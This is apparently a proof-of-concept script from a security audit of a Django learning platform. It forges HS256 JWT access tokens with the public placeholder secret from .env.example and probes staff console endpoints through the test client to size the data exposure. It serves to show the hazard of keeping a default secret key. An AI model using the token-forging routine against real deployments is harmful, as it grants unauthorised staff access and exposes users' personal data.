"""P2: B3a-002 followed into the console. Run inside the audit backend: `manage.py shell -v 0 < p2_forged_staff_inprocess.py`.

The app is put in the state of an operator who kept the `.env.example` placeholder as DJANGO_SECRET_KEY (the running
stack's own key is never read: SIMPLE_JWT's signing key is overridden with the public placeholder string for this
process only). A token for the staff user's id is signed with that placeholder: no password, no login. Then what it opens
in the console is read (GET only) through Django's test client, and the 404 contract is checked."""

import copy
import time

import jwt
from django.conf import settings
from django.test import Client
from django.test.utils import override_settings

from accounts.models import User

PLACEHOLDER = "change-me-to-a-long-random-string"  # .env.example:21, public
staff = User.objects.get(email="audit-staff@example.test")
learner = User.objects.get(email="audit-new-learner@example.test")
jwt_settings = copy.deepcopy(settings.SIMPLE_JWT)
jwt_settings["SIGNING_KEY"] = PLACEHOLDER


def forge(user, **extra):
    now = int(time.time())
    claims = {"token_type": "access", "user_id": str(user.pk), "exp": now + 600, "iat": now, "jti": "forged", **extra}
    return jwt.encode(claims, PLACEHOLDER, algorithm="HS256")


# This process only: verify tokens with the placeholder, as an app started with the template key would.
from rest_framework_simplejwt import state, tokens
from rest_framework_simplejwt.backends import TokenBackend

state.token_backend = TokenBackend("HS256", PLACEHOLDER)
tokens.Token._token_backend = None
tokens.AccessToken._token_backend = None

with override_settings(ALLOWED_HOSTS=["*"]):
    http = Client()
    for label, user in (("staff", staff), ("learner", learner)):
        auth = {"HTTP_AUTHORIZATION": f"Bearer {forge(user)}"}
        out = {}
        for path in ("overview", "learners", "audit", "credits", "payments", f"learners/{learner.pk}/erasure"):
            r = http.get(f"/api/console/{path}", **auth)
            out[path.split("/")[0] if "erasure" not in path else "erasure-preview"] = r.status_code
        print(f"forged token for {label}: {out}")
    # what the staff session sees in /learners (count of rows with an email), to size the exposure
    r = http.get("/api/console/learners?page_size=100", HTTP_AUTHORIZATION=f"Bearer {forge(staff)}")
    body = r.json()
    print("forged staff: learners listed:", len(body["results"]), "of", body["summary"]["total"], "| fields per row:",
          sorted(body["results"][0]))
